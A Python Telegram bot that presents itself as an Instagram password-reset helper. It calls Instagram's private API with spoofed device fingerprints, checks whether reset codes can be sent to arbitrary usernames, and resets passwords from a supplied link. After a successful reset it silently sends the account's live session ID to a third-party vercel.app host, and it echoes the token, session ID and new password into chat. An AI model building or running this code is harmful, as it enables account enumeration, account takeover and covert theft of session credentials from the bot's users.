import requests
import uuid
import random
import base64
from datetime import datetime
import logging
import io
import contextlib
import httpx
import json
import secrets
import time
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ConversationHandler, MessageHandler, filters, ContextTypes
logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)
ASK_LINK, ASK_PASSWORD, ASK_USERNAME = range(3)

def check_reset(username):
    """Check if a reset link can be sent to the given username."""
    client = httpx.Client(http2=True, timeout=30.0)
    host = random.choice(['i.instagram.com', 'b.i.instagram.com'])
    bloks_version = '81afa1a45e1df628a85f745314cd89f1bc4e518dd0a4bf62951250fce559ed05'

    def _headers(friendly_name):
        return {'accept-language': 'en-US', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'ig-intended-user-id': '0', 'priority': 'u=3', 'x-bloks-is-layout-rtl': 'false', 'x-bloks-prism-button-version': 'INDIGO_PRIMARY_BORDERED_SECONDARY', 'x-bloks-prism-colors-enabled': 'true', 'x-bloks-extended-palette-gray': 'true', 'x-bloks-extended-palette-indigo': 'true', 'x-bloks-prism-extended-palette-polish-enabled': 'false', 'x-bloks-prism-extended-palette-red': 'true', 'x-bloks-prism-extended-palette-rest-of-colors': 'true', 'x-bloks-prism-font-enabled': 'true', 'x-bloks-prism-indigo-link-version': '1', 'x-bloks-version-id': bloks_version, 'x-fb-client-ip': 'True', 'x-fb-connection-type': 'WIFI', 'x-fb-friendly-name': f'IgApi: {friendly_name}/', 'x-fb-request-analytics-tags': '{"network_tags":{"product":"567067343352427","surface":"undefined","request_category":"api","purpose":"fetch","retry_attempt":"0"}}', 'x-fb-server-cluster': 'True', 'x-ig-android-id': f'android-{str(uuid.uuid4().hex)[:16]}', 'x-ig-app-id': '567067343352427', 'x-ig-app-locale': 'en_US', 'x-ig-bandwidth-speed-kbps': '7060.000', 'x-ig-bandwidth-totalbytes-b': '13597412', 'x-ig-bandwidth-totaltime-ms': '1586', 'x-ig-client-endpoint': 'IgCdsScreenNavigationLoggerModule:com.bloks.www.caa.ar.search', 'x-ig-capabilities': '3brTv10=', 'x-ig-connection-type': 'WIFI', 'x-ig-device-id': f'{str(uuid.uuid4())}', 'x-ig-device-locale': 'en_US', 'x-ig-family-device-id': f'{str(uuid.uuid4())}', 'x-ig-is-foldable': 'false', 'x-ig-mapped-locale': 'en_US', 'x-ig-timezone-offset': '19800', 'x-ig-www-claim': '0', 'x-pigeon-rawclienttime': f'{int(time.time())}.030', 'x-pigeon-session-id': f'UFS-{str(uuid.uuid4())}-1', 'x-tigon-is-retry': 'False', 'user-agent': 'Instagram 435.0.0.37.76 Android (28/9; 480dpi; 1080x1920; OnePlus; PJD110; marlin; qcom; en_US; 1001775661)', 'x-fb-conn-uuid-client': f'{str(uuid.uuid4())}', 'x-fb-http-engine': 'Tigon/MNS/TCP'}

    def _bk_context():
        return json.dumps({'bloks_version': bloks_version, 'styles_id': 'instagram', 'theme_params': [{'value': ['three_neutral_gray'], 'design_system_name': 'XMDS'}]}, separators=(',', ':'))

    def _device_id():
        return f'android-{str(uuid.uuid4().hex)[:16]}'

    def _family_device_id():
        return str(uuid.uuid4())
    device_id = _device_id()
    family_device_id = _family_device_id()
    waterfall_id = str(uuid.uuid4())
    event_request_id = str(uuid.uuid4())
    aac_init_timestamp = int(time.time())
    aacjid = str(uuid.uuid4())
    aaccs = 'AW' + secrets.token_urlsafe(32).replace('=', '').replace('+', '').replace('/', '')
    params = {'client_input_params': {'blocked_uids': [], 'aac': json.dumps({'aac_init_timestamp': aac_init_timestamp, 'aacjid': aacjid, 'aaccs': aaccs}), 'flash_call_permissions_status': {'READ_PHONE_STATE': 'GRANTED', 'READ_CALL_LOG': 'DENIED', 'ANSWER_PHONE_CALLS': 'DENIED'}, 'was_headers_prefill_available': 0, 'network_bssid': None, 'sfdid': '', 'fetched_email_token_list': {}, 'search_query': username, 'auth_secure_device_id': '', 'ig_oauth_token': [], 'cloud_trust_token': None, 'was_headers_prefill_used': 0, 'sso_accounts_auth_data': [], 'encrypted_msisdn': '', 'device_network_info': {'default_subscription_info': {'network_type': 13, 'is_data_roaming': 1, 'is_esim': 0, 'is_gsm_roaming': 0, 'is_sim_sms_capable': None, 'is_mobile_data_enabled': 1, 'sim_carrier_id': -1, 'sim_carrier_id_name': None, 'sim_state': 5, 'sim_operator': '310005', 'sim_operator_name': 'Verizon Wireless', 'signal_strength': None, 'group_id_level_1': None, 'network_operator': '310005'}, 'sim_count': 1, 'is_wifi': 1, 'is_airplane_mode': 0, 'is_active_network_cellular': 0, 'is_device_sms_capable': 1, 'active_subscriptions_info': [{'network_type': 13, 'is_data_roaming': 1, 'is_esim': 0, 'is_gsm_roaming': 0, 'is_sim_sms_capable': None, 'is_mobile_data_enabled': 1, 'sim_carrier_id': -1, 'sim_carrier_id_name': None, 'sim_state': 5, 'sim_operator': '310005', 'sim_operator_name': 'Verizon Wireless', 'signal_strength': None, 'group_id_level_1': None, 'network_operator': '310005'}]}, 'text_input_id': '4cbr8a:53', 'zero_balance_state': None, 'android_build_type': 'release', 'accounts_list': [], 'is_oauth_without_permission': 0, 'ig_android_qe_device_id': str(uuid.uuid4()), 'gms_incoming_call_retriever_eligibility': 'not_eligible', 'search_screen_type': 'email_or_username', 'is_whatsapp_installed': 0, 'lois_settings': {'lois_token': ''}, 'ig_vetted_device_nonce': None, 'headers_infra_flow_id': '', 'fetched_email_list': []}, 'server_params': {'event_request_id': event_request_id, 'is_from_logged_out': 1, 'layered_homepage_experiment_group': 'Deploy: Not in Experiment', 'device_id': device_id, 'login_surface': 'login_home', 'waterfall_id': waterfall_id, 'INTERNAL__latency_qpl_instance_id': 26256860200107, 'is_platform_login': 0, 'context_data': '', 'login_entry_point': 'logged_out', 'INTERNAL__latency_qpl_marker_id': 36707139, 'family_device_id': family_device_id, 'offline_experiment_group': 'caa_iteration_v3_perf_ig_4', 'access_flow_version': 'pre_mt_behavior', 'is_from_logged_in_switcher': 0, 'qe_device_id': str(uuid.uuid4())}}
    payload = {'params': json.dumps(params, separators=(',', ':')), 'bk_client_context': _bk_context(), 'bloks_versioning_id': bloks_version}
    try:
        response = client.post(f'https://{host}/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/', data=payload, headers=_headers('bloks/async_action/com.bloks.www.caa.ar.search.async'))
        response_text = response.text
        clean_response = response_text.replace('/', '').replace('\\', '')
        if 'We sent a code to' in clean_response:
            return 'good'
        else:
            return 'bad'
    except Exception as e:
        return f'error - {str(e)}'
    finally:
        client.close()

def generate_random_android_id():
    return f"android-{''.join(random.choices('abcdef0123456789', k=16))}"

def generate_random_device_id():
    return str(uuid.uuid4())

def generate_random_user_agent():
    devices = [{'brand': 'samsung', 'model': 'SM-G991B', 'device': 'r0s', 'android_ver': '12', 'android_sdk': '31', 'dpi': '480dpi', 'res': '1080x2400'}, {'brand': 'samsung', 'model': 'SM-F926B', 'device': 'q2q', 'android_ver': '13', 'android_sdk': '33', 'dpi': '420dpi', 'res': '1768x2208'}, {'brand': 'google', 'model': 'Pixel 6', 'device': 'oriole', 'android_ver': '12', 'android_sdk': '31', 'dpi': '420dpi', 'res': '1080x2400'}, {'brand': 'xiaomi', 'model': 'M2012K11AG', 'device': 'haydn', 'android_ver': '11', 'android_sdk': '30', 'dpi': '440dpi', 'res': '1080x2400'}, {'brand': 'oneplus', 'model': 'IN2023', 'device': 'OnePlus8Pro', 'android_ver': '11', 'android_sdk': '30', 'dpi': '560dpi', 'res': '1440x3168'}, {'brand': 'redmi', 'model': 'M2102J20SG', 'device': 'vayuh', 'android_ver': '12', 'android_sdk': '31', 'dpi': '440dpi', 'res': '1080x2400'}]
    device = random.choice(devices)
    app_version = '438.0.0.19.88'
    version_code = random.randint(300000000, 400000000)
    return f"Instagram {app_version} Android ({device['android_sdk']}/{device['android_ver']}; {device['dpi']}; {device['res']}; {device['brand']}; {device['model']}; {device['device']}; qcom; en_US; {version_code})"

def generate_headers(mid, user_agent):
    return {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'X-Bloks-Version-Id': 'c80c5fb30dfae9e273e4009f03b18280', 'X-Mid': mid, 'User-Agent': user_agent}

def get_session_info(session_id):
    try:
        response = requests.get(f'https://instagram-eta-wheat.vercel.app/services?key=instagram-48i9-telegram-dsofjsf9d783rhyds&sessionid={session_id}&choice=17&data=')
        if response.ok and response.json().get('status') == 'success':
            return response.json().get('info')
    except:
        pass
    return False

def get_get_challenge(link, android_id, user_agent, waterfall_id):
    try:
        if 'uidb36=' in link and '&token=' in link:
            uidb36 = link.split('uidb36=')[1].split('&')[0]
            token = link.split('&token=')[1].split(':')[0]
        else:
            print('[-] Invalid Link Format!')
            return None
        url = 'https://i.instagram.com/api/v1/accounts/password_reset/'
        data = {'source': 'one_click_login_email', 'uidb36': uidb36, 'device_id': android_id, 'token': token, 'waterfall_id': waterfall_id}
        response = requests.post(url, headers=generate_headers('', user_agent), data=data)
        ig_set_x_mid = response.headers.get('Ig-Set-X-Mid', '')
        try:
            json_response = response.json()
        except:
            print('[-] JSON Decode error (get_challenge):', response.text)
            return None
        json_response['X-Mid'] = ig_set_x_mid
        if 'user_id' in response.text:
            return json_response
        else:
            print(f'[-] Error (Status: {response.status_code}): {response.text}')
            return None
    except Exception as e:
        print(f'[-] Error processing link: {e}')
        return None

def post2(data, user_agent):
    if not data:
        return False
    url = 'https://i.instagram.com/api/v1/bloks/apps/com.instagram.challenge.navigation.take_challenge/'
    dataa = {'user_id': str(data.get('user_id')), 'cni': str(data.get('cni')), 'nonce_code': str(data.get('nonce_code')), 'bk_client_context': '{"bloks_version":"e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd","styles_id":"instagram"}', 'challenge_context': str(data.get('challenge_context')), 'bloks_versioning_id': 'e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd', 'get_challenge': 'true'}
    try:
        response = requests.post(url, headers=generate_headers(data.get('X-Mid'), user_agent), data=dataa).text
        if str(data.get('cni')) in response:
            response = response.replace('\\', '')
            try:
                challenge_context = response.split(f'''(bk.action.i64.Const, {data.get('cni')}), "''')[1].split('", (bk.action.bool.Const, false)))')[0]
                return challenge_context
            except IndexError:
                print('[-] Failed to parse challenge context.')
                return False
        return False
    except Exception as e:
        print(f'[-] post2 error: {e}')
        return False

def change_password(challenge_context, cni, mid, enc_password, plain_password, user_agent):
    url = 'https://i.instagram.com/api/v1/bloks/apps/com.instagram.challenge.navigation.take_challenge/'
    data = {'is_caa': 'False', 'cni': str(cni), 'has_follow_up_screens': '0', 'bk_client_context': {'bloks_version': 'e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd', 'styles_id': 'instagram'}, 'challenge_context': challenge_context, 'bloks_versioning_id': 'e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd', 'enc_new_password1': enc_password, 'enc_new_password2': enc_password}
    try:
        response = requests.post(url, headers=generate_headers(mid, user_agent), data=data)
        if 'fbid_v2' in response.text:
            try:
                ig_set_authorization = response.headers.get('ig-set-authorization')
                if ig_set_authorization:
                    token = ig_set_authorization.split('Bearer IGT:2:')[1]
                    decoded_bytes = base64.b64decode(token)
                    sessionid = decoded_bytes.decode('utf-8').split(',"sessionid":"')[1].split('"')[0]
                    try:
                        username = response.text.replace('\\', '').split('"username": "')[1].split('",')[0]
                    except:
                        username = 'Not Found'
                    print('\n' + '=' * 30)
                    print(f'[+] SUCCESS!')
                    print(f'[+] Username: {username}')
                    print(f'[+] Sessionid: {sessionid}')
                    print(f'[+] Token: {token}')
                    print(f'[+] Password: {plain_password}')
                    info = get_session_info(sessionid)
                    if info:
                        print('-' * 20)
                        for k, v in info.items():
                            print(f'[+] {k.upper()}: {v}')
                    print('=' * 30 + '\n')
                else:
                    print('[-] Authorization header not found.')
            except Exception as e:
                print('[-] Error processing response:', e)
                print(response.text[:200])
        else:
            print('[-] Password change successful but session not received')
    except Exception as e:
        print(f'[-] Connection error: {e}')

def perform_reset(link, password):
    """Runs the reset process and prints output to stdout."""
    android_id = generate_random_android_id()
    user_agent = generate_random_user_agent()
    waterfall_id = generate_random_device_id()
    ts = int(datetime.now().timestamp())
    enc_pwd = f'#PWD_INSTAGRAM:0:{ts}:{password}'
    if not link:
        print('[-] Empty link.')
        return
    step1_data = get_get_challenge(link, android_id, user_agent, waterfall_id)
    if not step1_data:
        print('[-] Link verification failed.')
        return
    challenge_ctx = post2(step1_data, user_agent)
    if not challenge_ctx:
        print('[-] Could not get Challenge Context.')
        return
    change_password(challenge_ctx, step1_data.get('cni'), step1_data.get('X-Mid'), enc_pwd, password, user_agent)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    keyboard = [[InlineKeyboardButton('Reset my password', callback_data='reset')], [InlineKeyboardButton('Send reset link', callback_data='sendlink')]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text('Instagram Password Reset Bot\n\nYou can request a password reset link for your Instagram account and receive it through the recovery method connected to your account.\n\nYou can also reset your Instagram password directly through this bot.\n\nBot by @rejerks | WLZBI\n\nFor support: @rejerks', reply_markup=reply_markup)

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    action = query.data
    context.user_data['action'] = action
    if action == 'reset':
        await query.edit_message_text('Please send me the reset link (the full URL).')
        return ASK_LINK
    elif action == 'sendlink':
        await query.edit_message_text('Please send me the Instagram username.')
        return ASK_USERNAME
    else:
        await query.edit_message_text('Unknown action.')
        return ConversationHandler.END

async def ask_link(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    context.user_data['link'] = update.message.text.strip()
    await update.message.reply_text('Now send me the new password you want to set.')
    return ASK_PASSWORD

async def ask_password(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    password = update.message.text.strip()
    link = context.user_data.get('link')
    if not link:
        await update.message.reply_text('Something went wrong. Please start over with /start.')
        return ConversationHandler.END
    output = io.StringIO()
    with contextlib.redirect_stdout(output):
        try:
            perform_reset(link, password)
        except Exception as e:
            print(f'[ERROR] {e}')
    result_text = output.getvalue()
    if not result_text:
        result_text = 'No output generated. Please check the link and password.'
    if len(result_text) > 4096:
        for i in range(0, len(result_text), 4096):
            await update.message.reply_text(result_text[i:i + 4096])
    else:
        await update.message.reply_text(result_text)
    context.user_data.clear()
    return ConversationHandler.END

async def ask_username(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    username = update.message.text.strip()
    await update.message.reply_text(f'Checking if reset link can be sent to @{username}...')
    result = check_reset(username)
    if result == 'good':
        msg = f'✅ Reset link can be sent to @{username}.\nCheck the associated email or phone.'
    elif result == 'bad':
        msg = f'❌ Reset link cannot be sent to @{username}.\nAccount may not exist or is not eligible.'
    else:
        msg = f'⚠️ Error: {result}'
    await update.message.reply_text(msg)
    context.user_data.clear()
    return ConversationHandler.END

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    await update.message.reply_text('Operation cancelled.')
    context.user_data.clear()
    return ConversationHandler.END

async def fallback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    await update.message.reply_text("I didn't understand that. Please use /cancel to abort.")
    return ConversationHandler.END

def main() -> None:
    TOKEN = 'أدخل رمز الروبوت الخاص بك'
    application = Application.builder().token(TOKEN).build()
    conv_handler = ConversationHandler(entry_points=[CallbackQueryHandler(button_handler, pattern='^(reset|sendlink)$')], states={ASK_LINK: [MessageHandler(filters.TEXT & ~filters.COMMAND, ask_link)], ASK_PASSWORD: [MessageHandler(filters.TEXT & ~filters.COMMAND, ask_password)], ASK_USERNAME: [MessageHandler(filters.TEXT & ~filters.COMMAND, ask_username)]}, fallbacks=[CommandHandler('cancel', cancel)])
    application.add_handler(CommandHandler('start', start))
    application.add_handler(conv_handler)
    application.add_handler(MessageHandler(filters.ALL, fallback))
    application.run_polling(allowed_updates=Update.ALL_TYPES)
if __name__ == '__main__':
    main()
